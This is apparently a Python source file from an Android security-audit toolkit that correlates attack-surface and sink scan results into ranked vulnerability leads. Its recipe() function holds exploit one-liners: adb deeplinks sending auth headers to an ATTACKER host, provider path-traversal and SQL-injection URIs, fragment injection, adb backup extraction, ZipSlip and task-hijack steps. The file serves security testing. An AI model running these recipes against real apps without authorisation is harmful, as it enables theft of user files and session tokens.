#!/usr/bin/env python3
"""correlate.py — join surface.json x sinks.json into a SINK-ANCHORED source->sink candidate matrix.

Integrity rule (v2): a candidate is anchored to the exact file:line where its sink actually lives,
and is emitted only when that sink sits in — or is reachable from — a REAL source (exported
component, deeplink activity, exported/grant provider, the Application, or a payload/gadget class).
This kills the v1 fan-out (a class pairing with every activity) so "18/18" can no longer be met by
a blanket engine: each candidate cites a concrete sink location, and confidence is explicit.

confidence: high  = sink is in an exported source / deeplink / exported-or-grant provider / App
            medium = sink is in a helper/payload/gadget file reachable from a source
            (benign files with no sink produce NO candidate — the negative control)

v3 (handoff 02): with --paths (dataflow.py output) every lead carries a BASIS:
  path     a real source->sink path (entry component -> source -> hops -> sink, file:line each);
           confidence comes from the path's entry (exported/deeplink/provider = high, else medium)
  pattern  regex-only. For FLOW classes (an attacker value must reach the sink) a pattern lead with no
           path is demoted to LOW: it is a place to look, not a lead. Non-flow classes (hardcoded key,
           trust-all TLS, log leak...) keep their confidence: the pattern IS the bug.
  fact     manifest-proven (allowBackup, grant-chain provider, exported third-party SDK component...)
Without --paths the v2 behaviour is unchanged (graceful degradation when no path engine can run).

Usage:
  correlate.py --surface surface.json --sinks sinks.json [--paths paths.json] [--json candidates.json] [--pkg com.x]
"""
import json, argparse, os
from pathlib import Path

# class_id -> (label, source_kind, poc_mode, impact)
RULES = {
    'C1_deeplink_param':     ('deeplink param -> sensitive sink', 'deeplink', 'adb', 'redirect/creds/file via web link'),
    'C3_weak_host':          ('weak host validation', 'deeplink', 'adb', 'open-redirect / attacker content in trusted WebView'),
    'C4_webview_file':       ('WebView local-file / WebResourceResponse / parseUri', 'deeplink', 'adb', 'read app-private files; intent redirection via WebView'),
    'C5_intent_redirect':    ('intent redirection (confused deputy)', 'activity', 'companion', 'reach non-exported components w/ victim identity'),
    'C6_implicit_pick':      ('implicit-intent interception / result trust', 'activity', 'companion', 'arbitrary private-file read via trusted result'),
    'C7_insecure_bcast':     ('insecure/spoofable broadcast', 'broadcast', 'companion', 'any installed app harvests broadcast secrets'),
    'C8_deser_extras':       ('(de)serialization of extras / gadget', 'ipc', 'companion', 'readObject gadget / memory corruption in-process'),
    'C9_provider_traversal': ('content-provider path traversal', 'provider', 'adb', 'arbitrary file read/write with app privileges'),
    'C10_wide_fileprovider': ('over-broad FileProvider path', 'provider_grant', 'companion', 'arbitrary file read scope on any grantable URI'),
    'C11_dyn_load':          ('dynamic code loading / man-in-the-disk', 'app', 'adb', 'arbitrary code execution in victim process'),
    'C_file_io':             ('attacker-path file I/O (e.g. exported service log dump)', 'service', 'adb', 'cred/log/file leak to attacker-chosen path'),
    'C_provider_sqli':       ('ContentProvider SQL injection', 'provider', 'adb', 'read/modify provider DB via injected selection'),
    'C_provider_openfile':   ('provider openFile/openAssetFile traversal', 'provider', 'adb', 'arbitrary file read via decoded URI segment'),
    'C_pendingintent':       ('insecure/mutable PendingIntent', 'ipc', 'companion', 'hijack PendingIntent to act with victim identity'),
    'C_uri_grant_flags':     ('URI-permission grant primitive', 'ipc', 'companion', 'grant-chain to private provider/files'),
    'C_local_webserver':     ('embedded web-server path traversal', 'app', 'adb', 'arbitrary file read via localhost server'),
    'C12_crypto':            ('hardcoded key / weak crypto', 'static', 'static', 'all "encrypted" data trivially decryptable'),
    'C13_leftover_creds':    ('plaintext creds/URL in resources', 'static', 'static', 'leaked dev creds / endpoints'),
    'C_cmd':                 ('command / native exec', 'ipc', 'companion', 'command injection with tainted args'),
    # --- added 2026-11: measured against the external corpus (Oversecured + Android bug-bounty catalog), not just OVAA ---
    'C_trustall_tls':   ('accept-all TLS trust / hostname verifier', 'app', 'static', 'MITM: intercept TLS traffic (creds/session tokens)'),
    'C_webview_ssl':    ('WebView ignores SSL errors (proceed)', 'app', 'static', 'MITM attacker content into the app WebView'),
    'C_zipslip':        ('zip path traversal (ZipSlip)', 'app', 'companion', 'arbitrary file WRITE on extract -> code execution'),
    'C_world_perm':     ('world-readable/writable file mode', 'app', 'static', 'any app on device reads/writes this app\'s data'),
    'C_mitd':           ('man-in-the-disk (code/data from external storage)', 'app', 'adb', 'tamper the external file -> code exec / logic bypass'),
    'C_log_leak':       ('sensitive data written to logs', 'app', 'adb', 'creds/tokens via logcat (any app pre-API26)'),
    'C_clipboard':      ('sensitive data via clipboard', 'app', 'static', 'any app reads the clipboard (tokens/passwords)'),
    'C_task_hijack':    ('task hijacking (taskAffinity / launchMode)', 'manifest', 'companion', 'StrandHogg: overlay/phish under the victim task identity'),
    'C_allow_backup':   ('android:allowBackup=true', 'manifest', 'adb', 'adb backup extracts all app data on a non-rooted device'),
    'C_debuggable':     ('android:debuggable=true', 'manifest', 'adb', 'attach a debugger / run code as the app'),
    'C_cleartext':      ('cleartext traffic allowed', 'manifest', 'static', 'network MITM of the app\'s HTTP traffic'),
    # --- batch 2 ---
    'C_webview_debug':      ('WebView remote debugging enabled', 'app', 'static', 'inspect/drive the WebView via chrome://inspect'),
    'C_fragment_injection': ('Fragment injection (PreferenceActivity)', 'ipc', 'adb', 'load an arbitrary fragment into the exported settings screen'),
    'C_firebase_open':      ('exposed Firebase/cloud endpoint', 'static', 'static', 'open Firebase DB/bucket -> read/write (test /.json, public bucket)'),
    'C_insecure_random':    ('predictable randomness for security values', 'app', 'static', 'tokens/keys/IVs/OTPs are predictable -> forge'),
    'C_sticky_broadcast':   ('sticky broadcast (leak/spoof)', 'broadcast', 'companion', 'any app reads or injects the sticky broadcast payload'),
    'C_insecure_biometric': ('bypassable biometric auth (no CryptoObject)', 'app', 'static', 'biometric gate bypassable without a keystore-bound CryptoObject'),
    # --- handoff 02: Toshin/Oversecured classes that need a PATH (or a manifest fact), not a regex ---
    'C_webview_auth_leak':  ('auth headers / cookies sent to attacker URL', 'deeplink', 'adb', 'session token / auth header delivered to attacker host -> ATO'),
    'C_share_stream':       ('share-target / attacker Uri -> openInputStream (file theft)', 'activity', 'adb', 'copy app-private file (via file:// or own provider) to attacker-readable place'),
    'C_launchanywhere':     ('AccountManager KEY_INTENT from attacker options (LaunchAnywhere)', 'service', 'companion', 'launch any non-exported activity with system privileges'),
    'C_provider_call':      ('ContentProvider call() args -> dangerous sink', 'provider', 'adb', 'file read/write / SQL / intent launch via exported call()'),
    'C_calling_pkg_trust':  ('caller identity trusted by string compare', 'activity', 'companion', 'spoof referrer / prefix-matching package -> privileged result or action'),
    'C_setresult_intent':   ('incoming Intent reflected via setResult', 'activity', 'companion', 'attacker grant flags + data Uri come back to caller -> private provider access'),
    'C_provider_proxy':     ('provider proxies attacker Uri to ContentResolver', 'provider', 'adb', 'reach non-exported providers with the victim identity'),
    'C_intent_scheme':      ('intent:// URL -> Intent.parseUri -> start', 'deeplink', 'adb', 'web page launches non-exported components (intent redirection via WebView)'),
    'C_sms_send':           ('attacker input -> SmsManager.sendTextMessage', 'broadcast', 'adb', 'send SMS (premium/fraud) as the victim'),
    'C_sdk_exported':       ('exported third-party SDK component (merged manifest)', 'manifest', 'adb', 'SDK entry point reachable by any app/web link; audit its handling'),
}

# classes whose bug IS an attacker value reaching a sink: a regex hit without a path is only a place to look
FLOW_CLASSES = {
    'C1_deeplink_param', 'C4_webview_file', 'C5_intent_redirect', 'C6_implicit_pick', 'C8_deser_extras',
    'C9_provider_traversal', 'C_file_io', 'C_provider_sqli', 'C_provider_openfile', 'C_cmd',
    'C_webview_auth_leak', 'C_share_stream', 'C_launchanywhere', 'C_provider_call', 'C_calling_pkg_trust',
    'C_setresult_intent', 'C_provider_proxy', 'C_intent_scheme', 'C_sms_send',
}
# validation helpers: meaningful only on a file that also carries a real path
MODIFIER_CLASSES = {'C3_weak_host'}
# a path of class X also satisfies a regex lead of these classes in the same file (same bug, older name)
PATH_COVERS = {
    'C9_provider_traversal': {'C_provider_openfile', 'C_file_io'},
    'C_intent_scheme': {'C4_webview_file'},
    'C_webview_auth_leak': {'C4_webview_file', 'C1_deeplink_param'},
    'C4_webview_file': {'C1_deeplink_param'},
    'C_share_stream': {'C6_implicit_pick', 'C5_intent_redirect', 'C_file_io'},
    'C6_implicit_pick': {'C_file_io'},
    'C_provider_proxy': {'C_provider_openfile', 'C_provider_sqli'},
}


def last_seg(name):
    return (name or '').split('.')[-1]


def fqcn_suffixes(name):
    """'com.t.a.a' -> ('/com/t/a/a.java', '/com/t/a/a.kt'). Nested 'Outer$Inner' lives in Outer.java."""
    base = (name or '').split('$')[0].replace('.', '/')
    return ('/' + base + '.java', '/' + base + '.kt') if base else ()


def build_component_index(surface):
    """FQCN-suffix '/com/t/LoginActivity.java' -> component. Keyed on the full package path, never the
    basename: obfuscated apps reuse a.java across packages (handoff 02, finding 3)."""
    idx = {}
    for c in surface.get('components', []):
        for suf in fqcn_suffixes(c.get('name')):
            idx[suf] = c
    return idx


def owner_of(path, idx):
    """component whose FQCN matches this file path (longest suffix wins), else None."""
    p = '/' + (path or '').replace(os.sep, '/').lstrip('/')
    best = None
    for suf, c in idx.items():
        if p.endswith(suf) and (best is None or len(suf) > len(best[0])):
            best = (suf, c)
    return best[1] if best else None


def recipe(cid, src, pkg):
    sch = (src or {}).get('scheme'); host = (src or {}).get('host') or ''; path = (src or {}).get('path') or ''
    comp = (src or {}).get('name') or (src or {}).get('component') or '<component>'
    auth = (src or {}).get('authorities') or '<authority>'
    R = {
      'C1_deeplink_param': f'adb shell am start -a android.intent.action.VIEW -d "{sch}://{host}{path}?url=http://ATTACKER"',
      'C3_weak_host':      f'adb shell am start -a android.intent.action.VIEW -d "{sch}://{host}{path}?url=http://evil{host or "example.com"}"',
      'C4_webview_file':   f'adb shell am start -a android.intent.action.VIEW -d "{sch}://{host}{path}?url=file:///sdcard/Download/payload.html" (host payload: fetch file:///data/data/{pkg}/..)',
      'C9_provider_traversal': f'adb shell content read --uri "content://{auth}/..%2F..%2Fdata%2Fdata%2F{pkg}%2Fshared_prefs%2Fx.xml"',
      'C_provider_openfile':   f'adb shell content read --uri "content://{auth}/..%2F..%2Fdata%2Fdata%2F{pkg}%2Fshared_prefs%2Fx.xml"',
      'C_provider_sqli':       f'adb shell content query --uri content://{auth}/x --where "1=1) UNION SELECT ...--"',
      'C11_dyn_load':      'drop malicious DEX/APK at the loaded world-writable path (e.g. /sdcard/updater.apk) -> relaunch victim',
      'C_local_webserver': 'reach the app embedded web server on localhost; GET ../../ traversal path',
      'C_file_io':         f'adb shell am startservice -n {pkg}/{comp} -a <ACTION> --es <extra.file> /sdcard/out.txt then read it',
      'C5_intent_redirect':f'companion: nest Intent -> non-exported component; send via {comp} (outer.putExtra("...", innerIntent))',
      'C6_implicit_pick':  f'companion: register ACTION_PICK/GET_CONTENT; return Uri.fromFile(/data/data/{pkg}/shared_prefs/..)',
      'C7_insecure_bcast': 'companion: register a receiver for the unprotected action; read secret extras in onReceive',
      'C8_deser_extras':   f'companion: send malicious Serializable/Parcelable extra to {comp} (reads getExtras())',
      'C10_wide_fileprovider': f'companion: obtain grant to content://{auth}/<abs path> via redirect/grant chain -> read',
      'C_pendingintent':   f'companion: fill the blank base Intent of a mutable PendingIntent leaked by {comp}',
      'C_uri_grant_flags': f'companion: ride FLAG_GRANT_*_URI_PERMISSION from {comp} to a private content URI',
      'C_cmd':             f'companion/adb: pass tainted args into the exec/ProcessBuilder in {comp}',
      'C12_crypto':        'static: extract key/algorithm from decompiled code (grep); no device needed',
      'C13_leftover_creds':'static: grep resources for creds/URLs; no device needed',
      'C_trustall_tls':    'static: confirm the custom TrustManager/HostnameVerifier accepts any cert; MITM with a proxy (Burp CA not trusted = still works) -> read/modify TLS traffic',
      'C_webview_ssl':     'static: onReceivedSslError calls proceed(); MITM the WebView origin -> inject content / steal session',
      'C_zipslip':         f'companion: craft an archive with an entry named "../../<path>" and feed it to the app import/unzip; confirm a file written outside the target dir (e.g. overwrite a loaded .dex/.so in /data/data/{pkg})',
      'C_world_perm':      f'adb/companion: a second app reads/writes the MODE_WORLD_* file under /data/data/{pkg} (or adb pulls it) -> data theft/tamper',
      'C_mitd':            f'adb: push a tampered .dex/.so/config to the external path the app loads (adb push evil /sdcard/...), relaunch {pkg}, observe it load attacker code/data',
      'C_log_leak':        f'adb logcat | grep the leaked secret while exercising {pkg} (pre-API26 any app with READ_LOGS reads it)',
      'C_clipboard':       'static/adb: a background app polls getPrimaryClip() to lift the copied token/password',
      'C_task_hijack':     f'companion: set taskAffinity="{pkg}" + launchMode=singleTask on an attacker activity to hijack/overlay the victim task (StrandHogg); phish or capture input',
      'C_allow_backup':    f'adb backup -f out.ab {pkg} ; abe unpack -> read all app private data (no root needed)',
      'C_debuggable':      f'adb: run-as {pkg} / attach jdb to the debuggable process -> read memory, run code as the app',
      'C_cleartext':       f'intercept {pkg} HTTP (cleartext) on-path -> read/modify traffic (creds/tokens)',
      'C_webview_debug':   f'launch {pkg}, open chrome://inspect on a connected host -> drive/read the WebView DOM',
      'C_fragment_injection': f'adb shell am start -n {pkg}/{comp} --es ":android:show_fragment" <arbitrary.Fragment>',
      'C_firebase_open':   'static: hit the Firebase URL + "/.json" (RTDB) or list the appspot/storage bucket for public read/write',
      'C_insecure_random': 'static: reproduce the predictable value (seed/PRNG) offline -> forge the token/key/IV',
      'C_sticky_broadcast':'companion: register for the sticky action (read leaked payload) or sendStickyBroadcast a spoofed one',
      'C_insecure_biometric': 'static: confirm authenticate() uses no CryptoObject -> bypass via the callback without the keystore key',
      'C_webview_auth_leak': f'adb shell am start -a android.intent.action.VIEW -d "{sch}://{host}{path}?url=https://ATTACKER/" -> read Authorization header / cookie at ATTACKER',
      'C_share_stream':    f'adb shell am start -a android.intent.action.SEND -t "*/*" -n {pkg}/{comp} --eu android.intent.extra.STREAM "file:///data/data/{pkg}/shared_prefs/x.xml" -> find the copy',
      'C_launchanywhere':  f'companion: AccountManager.addAccount(<type>, .., options{{next_intent=Intent(-> non-exported target)}}) via {comp}',
      'C_provider_call':   f'adb shell content call --uri content://{auth} --method <m> --arg <attacker value>',
      'C_calling_pkg_trust': f'companion: package name matching the prefix (or EXTRA_REFERRER spoof) -> call {comp}, read the privileged result',
      'C_setresult_intent': f'companion: startActivityForResult({comp}) with data=content://<private provider>, flags=FLAG_GRANT_READ_URI_PERMISSION -> read the returned grant',
      'C_provider_proxy':  f'adb shell content query --uri "content://{auth}/x?uri=content://<non-exported authority>/..."',
      'C_intent_scheme':   'page in the app WebView: <a href="intent:#Intent;component=<pkg>/<private activity>;end">',
      'C_sms_send':        f'adb shell am broadcast -n {pkg}/{comp} --es phonenumber <n> --es message <m>',
      'C_sdk_exported':    f'adb shell am start -n {pkg}/{comp} (+ its deeplink/extras) ; audit the SDK handler',
    }
    return R.get(cid, '(see SKILL class recipe)')


import re
_LIT_KEY = re.compile(r'(?i)\b\w*(key|secret|passw\w*|token)\w*\s*=\s*"[^"]{8,}"')
# v3 SHAPE checks for non-flow pattern classes: the API being present is not the bug; the bug's shape is.
# Measured on example-target: 11/11 sampled pattern-highs without these shapes were false positives (library crypto
# primitives, createPackageContext(x, 0), a zip import, a delegating setHostnameVerifier...).
SHAPES = {
    'C12_crypto': lambda t: bool(re.search(r'Cipher\.getInstance\s*\(\s*"(AES|DES|DESede|RC4|Blowfish)"|"[^"]*/ECB/|"(DES|RC4)[/"]', t))
                  or ('SecretKeySpec' in t and (bool(_LIT_KEY.search(t)) or bool(re.search(r'SecretKeySpec\s*\(\s*("|new\s+byte\s*\[\s*\]\s*\{)|"[^"]{8,}"\.getBytes\s*\(', t)))),
    'C11_dyn_load': lambda t: any(('IGNORE_SECURITY' in g or re.search(r',\s*[2367]\s*$', g.strip()))
                                  and not re.match(r'\s*"(com\.google\.android\.gms|android)"', g)
                                  for g in re.findall(r'createPackageContext\s*\(([^;]*?)\)\s*[;.]', t, re.S))
                  or bool(re.search(r'(DexClassLoader|PathClassLoader|System\.load\w*)\s*\([^;]*(getExternal|/sdcard|Environment\.)', t, re.S)),
    'C_zipslip': lambda t: _zip_entry_file(t) and 'getCanonical' not in t,
    'C_webview_ssl': lambda t: bool(re.search(r'onReceivedSslError[^{]*\{(?:(?!\n\s*(?:public|private|protected)\s).)*?\.proceed\s*\(\s*\)', t, re.S)),
    'C_trustall_tls': lambda t: bool(re.search(r'checkServerTrusted\s*\([^)]*\)\s*(throws[^{]*)?\{\s*\}', t))
                      or 'ALLOW_ALL_HOSTNAME_VERIFIER' in t or 'AllowAllHostnameVerifier' in t
                      or bool(re.search(r'verify\s*\(\s*String\s+\w+\s*,\s*SSLSession\s+\w+\s*\)\s*\{\s*return\s+true\s*;', t)),
    # implicit action + no receiver permission + a sensitive-looking payload (a launcher badge count is not a leak)
    'C7_insecure_bcast': lambda t: bool(re.search(r'new\s+Intent\s*\(\s*"[^"]+"\s*\)', t))
                         and bool(re.search(r'sendBroadcast\s*\(\s*\w+\s*\)', t))
                         and bool(re.search(r'(?i)putExtra\s*\([^;]*(token|passw|session|secret|credential|auth|login|cookie|email|phone|card)', t)),
}
def _zip_entry_file(t):
    """new File(dir, <ZIP ENTRY>.getName()) -- not File.getName() (`file.getName() + ".tmp"` is a FP on example-target)."""
    names = set(re.findall(r'\b(?:Zip|Jar|Tar\w*|Archive)Entry\s+(\w+)\s*[=;:,)]', t))
    for m in re.finditer(r'new\s+File\s*\([^;{]*?\b(\w+)\.getName\s*\(\s*\)\s*\)', t):
        v = m.group(1)
        if v in names or re.search(r'(?i)entry', v):
            return True
    return False


REVIEW_ONLY = {'C_clipboard', 'C_local_webserver'}     # real feature, sensitivity unknown statically -> medium


def apply_shapes(c, root):
    cid = c['class_id']
    if c['confidence'] != 'high' or c.get('basis') != 'pattern':
        return
    if cid in REVIEW_ONLY:
        c['confidence'] = 'medium'; c['note'] = 'feature present; sensitivity of the data needs review'
        return
    shape = SHAPES.get(cid)
    if not shape:
        return
    f = os.path.join(root or '', c['anchor_file'])
    try:
        t = open(f, errors='replace').read()
    except Exception:
        return
    if not shape(t):
        c['confidence'] = 'low'
        c['note'] = f'API present but not the {cid} bug shape (see correlate.SHAPES)'


def apply_paths(candidates, paths, surface, dl_by_comp, pkg, n, root=None):
    """Merge dataflow paths into the regex candidates (see module doc, v3)."""
    out, by_key = [], {}
    for p in paths:
        cid = p['class_id']
        if cid not in RULES:
            continue
        # anchor = where attacker data ENTERS (the source's file); the sink file:line stays in sink_refs.
        # Same file for intra-method paths; for OVAA onActivityResult -> FileUtils.openInputStream it is MainActivity.
        sf = p['source'].get('file') or p['sink']['file']
        sink_ref = f"{p['sink']['file']}:{p['sink']['line']}"
        key = (cid, sf)
        hop = {'entry': p['entry'], 'source': p['source'], 'hops': p['hops'], 'sink': p['sink'], 'engine': p['engine']}
        if p.get('validated'):
            hop['validated'] = p['validated']
        if key in by_key:
            c = by_key[key]
            if sink_ref not in c['sink_refs']:
                c['sink_refs'].append(sink_ref)
            c['paths'].append(hop)
            rk = {'low': 0, 'medium': 1, 'high': 2}
            if rk.get(p['confidence'], 1) > rk.get(c['confidence'], 1):
                c['confidence'] = p['confidence']
            continue
        label, _kind, mode, impact = RULES[cid]
        comp = p['entry'].get('component')
        dl = (dl_by_comp.get(comp) or [None])[0]
        src = dict(dl or {}, name=comp, component=comp)
        for sc in surface.get('components', []):
            if sc.get('name') == comp and sc.get('authorities'):
                src['authorities'] = sc['authorities']
        n += 1
        c = {'id': f'A{n:02d}', 'class_id': cid, 'class': label, 'confidence': p['confidence'],
             'source': (f"{dl.get('scheme')}://{dl.get('host') or ''}{dl.get('path') or ''}" if dl else
                        (comp or f"helper:{p['source']['method']}")),
             'component': comp, 'anchor_file': sf, 'poc_mode': mode,
             'sink_refs': [sink_ref], 'recipe': recipe(cid, src, pkg), 'impact': impact,
             'basis': 'path', 'paths': [hop]}
        by_key[key] = c
        out.append(c)
    path_files = {k[1] for k in by_key}
    covered = {(cc, k[1]) for k in by_key for cc in PATH_COVERS.get(k[0], ())} | set(by_key)
    for c in candidates:
        key = (c['class_id'], c['anchor_file'])
        if key in covered:
            pc = by_key.get(key)
            if pc:                                   # same class+file: the path lead absorbs the regex refs
                for r in c['sink_refs']:
                    if r not in pc['sink_refs']:
                        pc['sink_refs'].append(r)
            continue                                 # an older-class regex lead for a bug the path already names
        if c['class_id'] in FLOW_CLASSES:
            c['confidence'] = 'low'
            c['basis'] = 'pattern'
            c['note'] = 'regex only: no source->sink path found (FlowDroid/semgrep); verify reachability by hand'
        elif c['class_id'] == 'C_pendingintent' and 'PendingIntent.get' not in c.get('sink_apis', []):
            c['confidence'] = 'low'                  # a bare `new Intent()` / FLAG_MUTABLE with no PendingIntent built here
            c['note'] = 'no PendingIntent.get* in this file'
        elif c['class_id'] in MODIFIER_CLASSES:
            c['confidence'] = 'medium' if c['anchor_file'] in path_files else 'low'
            c['basis'] = 'pattern'
        else:
            apply_shapes(c, root)
        out.append(c)
    return out, n


def lead_key(c):
    return f"{c['class_id']}@{c['anchor_file']}"


def apply_frida_gate(candidates, evidence_dir):
    """Finding 7: a static lead below high becomes high only when a device run PROVED the sink fires with
    attacker input: a prove-android bundle with status PASS, frida=true (a sink hook observed it), and a
    lead_key naming this exact class@file. A PASS without frida, a FAIL, or a bundle for another lead
    changes nothing. Static paths alone never reach this tier for non-exported entries."""
    proofs = {}
    for vj in sorted(Path(evidence_dir).glob('*/verdict.json')):
        try:
            v = json.load(open(vj))
        except Exception:
            continue
        if v.get('status') == 'PASS' and v.get('frida') and v.get('lead_key'):
            proofs[v['lead_key']] = str(vj.parent)
    for c in candidates:
        b = proofs.get(lead_key(c))
        if b and c['confidence'] != 'high':
            c['confidence'] = 'high'
            c['basis'] = (c.get('basis') or 'pattern') + '+frida'
            c['evidence'] = b
    return candidates


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--surface', required=True)
    ap.add_argument('--sinks', required=True)
    ap.add_argument('--pkg')
    ap.add_argument('--json')
    ap.add_argument('--paths', help='dataflow.py paths.json: leads get a real source->sink path + path-derived confidence')
    ap.add_argument('--evidence', help='targets/<t>/evidence: a PASS prove-android bundle with --frida-script and a matching '
                    '--lead-key promotes that lead to high (finding 7 gate); nothing else can')
    args = ap.parse_args()
    paths = json.load(open(args.paths))['paths'] if args.paths else None

    surface = json.load(open(args.surface))
    sinks = json.load(open(args.sinks))
    pkg = args.pkg or surface.get('package') or '<pkg>'
    own_paths = ['/' + o.replace('.', '/') + '/' for o in
                 (surface.get('own_prefixes') or [surface.get('own_prefix') or pkg]) if o] + ['/defpackage/']
    comp_idx = build_component_index(surface)
    deeplinks = surface.get('deeplinks', [])
    dl_by_comp = {}
    for d in deeplinks:
        dl_by_comp.setdefault(d.get('component'), []).append(d)
    root = sinks.get('root')

    def rel(path):
        if root and path and os.path.abspath(path).startswith(os.path.abspath(root) + os.sep):
            return os.path.relpath(path, root)
        return path

    # group sink hits by (class_id, owning_file); anchor each to its real location
    seen = {}
    candidates = []
    n = 0
    for h in sinks['hits']:
        cid = h['class_id']
        if cid.startswith('EXT_'):            # semgrep/mobsfscan enrichment — attach as evidence, not standalone
            continue
        if cid not in RULES:
            continue
        label, kind, mode, impact = RULES[cid]
        fname = os.path.basename(h['file'])
        rpath = rel(h['file'])
        key = (cid, rpath)                      # full path: a.java in two packages = two leads
        if key in seen:
            seen[key]['sink_refs'].append(f"{rpath}:{h['line']}")
            seen[key]['sink_apis'].append(h.get('api'))
            continue

        owner = owner_of(h['file'], comp_idx)
        # resolve the source + confidence for this sink location
        if kind in ('static',):
            src = {'component': '(resources/constants)'}; conf = 'high'; tgt = f"static:{fname}"
        elif kind == 'deeplink':
            # the deeplink(s) of the activity that actually holds the sink (finding 2), never deeplinks[0]
            own_dls = dl_by_comp.get(owner.get('name')) if owner else None
            if own_dls:
                src = own_dls[0]
                tgt = f"{src.get('scheme')}://{src.get('host') or ''}{src.get('path') or ''}"
                conf = 'high' if (owner.get('exported_raw') == 'true' or owner.get('exported_implicit')
                                  or owner.get('own')) else 'medium'
            else:
                src = owner or {'component': rpath}
                tgt = f"helper:{rpath} (no deeplink activity holds this sink)"
                conf = 'medium'
        elif kind in ('provider', 'provider_grant'):
            src = owner if (owner and owner.get('type') == 'provider') else (owner or {'component': rpath})
            exp = src.get('exported_raw') == 'true'
            grant = src.get('grantUriPermissions')
            conf = 'high' if (exp or grant) else 'medium'
            tgt = f"provider {src.get('authorities') or fname}"
        elif kind == 'app':
            src = {'component': '(Application / dynamic loader)'}; tgt = f"app:{fname}"
            conf = 'high' if any(op in h['file'] for op in own_paths) else 'medium'
        elif kind == 'broadcast':
            src = {'component': '(app-wide sendBroadcast)'}; tgt = f"broadcast:{fname}"
            conf = 'high' if any(op in h['file'] for op in own_paths) else 'medium'
        else:  # activity / service / ipc  -> must sit in a real exported source, else it's a gadget/payload
            src = owner or {'component': fname}
            if owner and (owner.get('exported_raw') == 'true' or owner.get('exported_implicit')):
                conf = 'high'; tgt = owner.get('name')
            else:
                conf = 'medium'; tgt = f"payload/helper:{rpath}"   # gadget classes (DeleteFilesSerializable, ...) — real, but triggered via a source

        n += 1
        cand = {
            'id': f'A{n:02d}', 'class_id': cid, 'class': label, 'confidence': conf,
            'source': tgt, 'component': (owner or {}).get('name'), 'anchor_file': rpath, 'poc_mode': mode,
            'sink_refs': [f"{rpath}:{h['line']}"], 'recipe': recipe(cid, src, pkg), 'impact': impact,
            'basis': 'pattern', 'sink_apis': [h.get('api')],
        }
        seen[key] = cand
        candidates.append(cand)

    if paths is not None:
        candidates, n = apply_paths(candidates, paths, surface, dl_by_comp, pkg, n, root)
        seen = {(c['class_id'], c['anchor_file']): c for c in candidates}

    # surface-anchored pass (v3): a grant-chain-reachable provider (exported=false +
    # grantUriPermissions=true) is a real class-2 confused-deputy target even with NO code sink —
    # the grant is transferred implicitly via an exported activity that forwards an attacker Intent
    # carrying FLAG_GRANT_*. Sink-anchoring alone misses it, so seed it from the manifest fact.
    for c in surface.get('components', []):
        if c.get('type') != 'provider' or not c.get('grant_chain_reachable'):
            continue
        fname = last_seg(c.get('name')) + '.java'
        if any(v.get('component') == c.get('name') and k[0] in
               ('C_uri_grant_flags', 'C9_provider_traversal', 'C_provider_openfile') for k, v in seen.items()):
            continue                                  # already seeded from a code sink — don't dup
        label, _kind, mode, impact = RULES['C_uri_grant_flags']
        src = {'component': 'an exported activity that forwards the attacker Intent',
               'authorities': c.get('authorities'), 'name': None}
        n += 1
        cand = {
            'id': f'A{n:02d}', 'class_id': 'C_uri_grant_flags', 'class': label,
            'confidence': 'high',                     # manifest-proven grantable private provider
            'source': f"provider {c.get('authorities') or fname} (exported=false + grantUriPermissions)",
            'component': c.get('name'), 'anchor_file': 'AndroidManifest.xml', 'poc_mode': mode,
            'sink_refs': [f"AndroidManifest.xml:<provider {c.get('authorities') or ''}>"],
            'recipe': recipe('C_uri_grant_flags', src, pkg), 'impact': impact, 'basis': 'fact',
        }
        seen[('C_uri_grant_flags', 'manifest:' + (c.get('name') or ''))] = cand
        candidates.append(cand)

    # manifest-config pass: whole-app/manifest classes with no code sink (backup/debuggable/cleartext/
    # task-hijack). These are high-frequency bug-bounty classes the sink scan structurally cannot see;
    # seeding them from the manifest fact is how the catalog measures against the external corpus, not OVAA.
    af = surface.get('app_flags') or {}
    mani = []
    if af.get('allowBackup') == 'true':
        mani.append(('C_allow_backup', 'AndroidManifest.xml <application allowBackup="true">'))
    if af.get('debuggable') == 'true':
        mani.append(('C_debuggable', 'AndroidManifest.xml <application debuggable="true">'))
    if af.get('usesCleartextTraffic') == 'true':
        mani.append(('C_cleartext', 'AndroidManifest.xml <application usesCleartextTraffic="true">'))
    for c in surface.get('components', []):
        if c.get('type') not in ('activity', 'activity-alias'):
            continue
        ta = c.get('taskAffinity'); lm = c.get('launchMode') or ''
        if ((ta not in (None, '', pkg)) or lm in ('singleTask', 'singleInstance')) \
           and (c.get('exported_raw') == 'true' or c.get('exported_implicit')):
            mani.append(('C_task_hijack', f"activity {c.get('name')} (taskAffinity={ta!r} launchMode={lm!r})"))
    for cid, source_label in mani:
        key = (cid, source_label[:40])
        if key in seen:
            continue
        label, _kind, mode, impact = RULES[cid]
        n += 1
        cand = {
            'id': f'A{n:02d}', 'class_id': cid, 'class': label, 'confidence': 'high',  # manifest-proven fact
            'source': source_label, 'anchor_file': 'AndroidManifest.xml', 'poc_mode': mode,
            'sink_refs': [f"AndroidManifest.xml:{cid}"], 'recipe': recipe(cid, {}, pkg), 'impact': impact,
            'basis': 'fact',
        }
        seen[key] = cand
        candidates.append(cand)

    # exported third-party SDK components (merged manifest): a fact, not a finding -- each is an entry point
    # nobody on the app team reviewed. Permission-guarded ones are skipped. Only with --paths (v3 flow).
    if paths is not None:
        for c in surface.get('components', []):
            if c.get('own') or c.get('permission') or c.get('type') == 'provider' and not c.get('exported_raw') == 'true':
                continue
            if not (c.get('exported_raw') == 'true' or c.get('exported_implicit')):
                continue
            label, _k, mode, impact = RULES['C_sdk_exported']
            dl = (dl_by_comp.get(c.get('name')) or [None])[0]
            n += 1
            candidates.append({
                'id': f'A{n:02d}', 'class_id': 'C_sdk_exported', 'class': label, 'confidence': 'medium',
                'source': c.get('name') + (f" ({dl.get('scheme')}://{dl.get('host') or ''})" if dl else ''),
                'component': c.get('name'), 'anchor_file': 'AndroidManifest.xml', 'poc_mode': mode,
                'sink_refs': [f"AndroidManifest.xml:<{c.get('type')} {c.get('name')}>"],
                'recipe': recipe('C_sdk_exported', {'name': c.get('name')}, pkg), 'impact': impact, 'basis': 'fact',
            })

    if args.evidence:
        apply_frida_gate(candidates, args.evidence)

    hi = sum(1 for c in candidates if c['confidence'] == 'high')
    out = {'package': pkg, 'count': len(candidates), 'high_confidence': hi,
           'modes': {m: sum(1 for c in candidates if c['poc_mode'] == m) for m in ('adb', 'companion', 'static')},
           'candidates': candidates}
    if args.json:
